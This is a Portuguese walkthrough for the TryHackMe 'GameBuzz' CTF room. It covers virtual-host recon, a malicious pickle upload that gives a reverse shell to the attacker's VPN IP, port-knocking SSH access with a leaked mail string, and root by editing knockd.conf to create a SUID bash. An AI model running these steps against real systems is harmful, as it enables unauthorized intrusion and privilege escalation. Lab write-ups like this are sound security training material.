# GameBuzz

Sala: [GameBuzz](https://tryhackme.com/room/gamebuzz) · Challenge · Hard · Incognito 2.0 CTF

Inicie a máquina alvo e use a Kali local conectada à VPN. Substitua `<IP>` pelo endereço da Lab Machine e `<VPN_IP>` pelo IP da sua Kali na VPN. A sala pode levar alguns minutos para iniciar.

## 1. Localizar o ponto de entrada

```bash
export IP=<IP>
nmap -Pn -sV -p22,80 "$IP"
curl -s -H 'Host: incognito.com' "http://$IP/" | head -n 40
curl -s -H 'Host: dev.incognito.com' "http://$IP/robots.txt"
curl -s -H 'Host: dev.incognito.com' "http://$IP/secret/upload/"
```

O site principal indica o domínio `incognito.com`. Suas avaliações de jogos enviam a `/fetch` um campo JSON chamado `object`, que aponta para arquivos `.pkl`. No subdomínio `dev`, o `robots.txt` leva a `/secret`, e a página `/secret/upload/` aceita um arquivo no campo `the_file`. A combinação permite enviar um objeto Python serializado e pedir que a aplicação o carregue. Deserializar um pickle vindo do usuário executa o método `__reduce__` do objeto.

Confirme na ferramenta de rede do navegador ou em um proxy a estrutura da requisição de avaliação. Como a aplicação usa *virtual hosts*, os comandos e o script abaixo enviam o cabeçalho `Host` explicitamente; não exigem alteração em `/etc/hosts`.

## 2. Upload e shell inicial

Na Kali, abra um terminal para receber a conexão, escolha a porta e identifique seu IP da VPN:

```bash
ip -4 addr show tun0
nc -lvnp 4444
```

Em outro terminal, na pasta `series/incognito-2-ctf` deste repositório, instale `requests` se necessário e execute o [script auxiliar](scripts/gamebuzz_pickle.py) com os IPs da sua sessão:

```bash
python3 -m venv /tmp/gamebuzz-venv
/tmp/gamebuzz-venv/bin/pip install requests
/tmp/gamebuzz-venv/bin/python scripts/gamebuzz_pickle.py "$IP" <VPN_IP> --port 4444
```

O script envia `gamebuzz.pkl` para o upload de `dev.incognito.com` e solicita `/fetch` com `object=/var/upload/gamebuzz.pkl`. O pickle chama `os.system` para estabelecer uma shell reversa. A requisição `/fetch` pode terminar com erro ou por tempo esgotado depois que a shell conectar; confirme o resultado no terminal que executa `nc`.

Na shell recebida, confira a identidade e leia a primeira flag:

```bash
id
cat /home/dev2/user.txt
```

## 3. Acesso a `dev1`

Inspecione as contas, o correio local e as configurações de *port knocking*:

```bash
cat /etc/passwd | grep -E 'dev1|dev2'
cat /var/mail/dev1
cat /etc/knockd.conf
```

O recado para `dev1` traz uma cadeia semelhante a um hash e sugere “knock yourself in”. A configuração do `knockd` mostra a sequência TCP que abre SSH: `5020`, `6120`, `7340`. **Use a cadeia inteira do recado como senha de SSH**, não a senha original que eventualmente corresponderia ao hash.

Na Kali, envie os três toques em ordem e conecte-se como `dev1`:

```bash
knock "$IP" 5020 6120 7340 -d 200
ssh dev1@"$IP"
```

Se a porta continuar filtrada, repita a sequência após confirmar que a Lab Machine terminou de iniciar. A conta `dev2` também pode ser acessível a partir da shell inicial; a primeira flag já está legível sem essa troca.

## 4. Elevação para root

Como `dev1`, veja as permissões do usuário e a ACL do arquivo de configuração:

```bash
sudo -l
getfacl /etc/knockd.conf
cp /etc/knockd.conf /tmp/knockd.conf.gamebuzz.bak
```

O usuário pode reiniciar `/etc/init.d/knockd` com `sudo` e editar `/etc/knockd.conf`. Na seção `[openSSH]`, substitua apenas a linha `command` pela instrução abaixo, preservando a sequência e os outros campos:

```ini
command = /bin/bash -c 'cp /bin/bash /tmp/root_bash; chmod 4755 /tmp/root_bash'
```

Depois de salvar o arquivo, reinicie o serviço como `dev1`:

```bash
sudo /etc/init.d/knockd restart
```

Na Kali, execute de novo `knock "$IP" 5020 6120 7340 -d 200`. De volta à sessão de `dev1`, a ação de abertura criou uma cópia SUID do Bash em `/tmp`. O parâmetro `-p` preserva o privilégio efetivo:

```bash
ls -l /tmp/root_bash
/tmp/root_bash -p
id
cat /root/root.txt
```

Após registrar a flag, restaure a configuração original e remova a cópia temporária dentro da máquina do laboratório. Encerre a Lab Machine ao terminar.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| - | 1 | user.txt | `d14...` |
| - | 2 | root.txt | `9dc...` |

## Arquivos auxiliares

- [gamebuzz_pickle.py](scripts/gamebuzz_pickle.py) — gera o pickle, envia ao endpoint de upload e aciona `/fetch` com o caminho do objeto serializado.
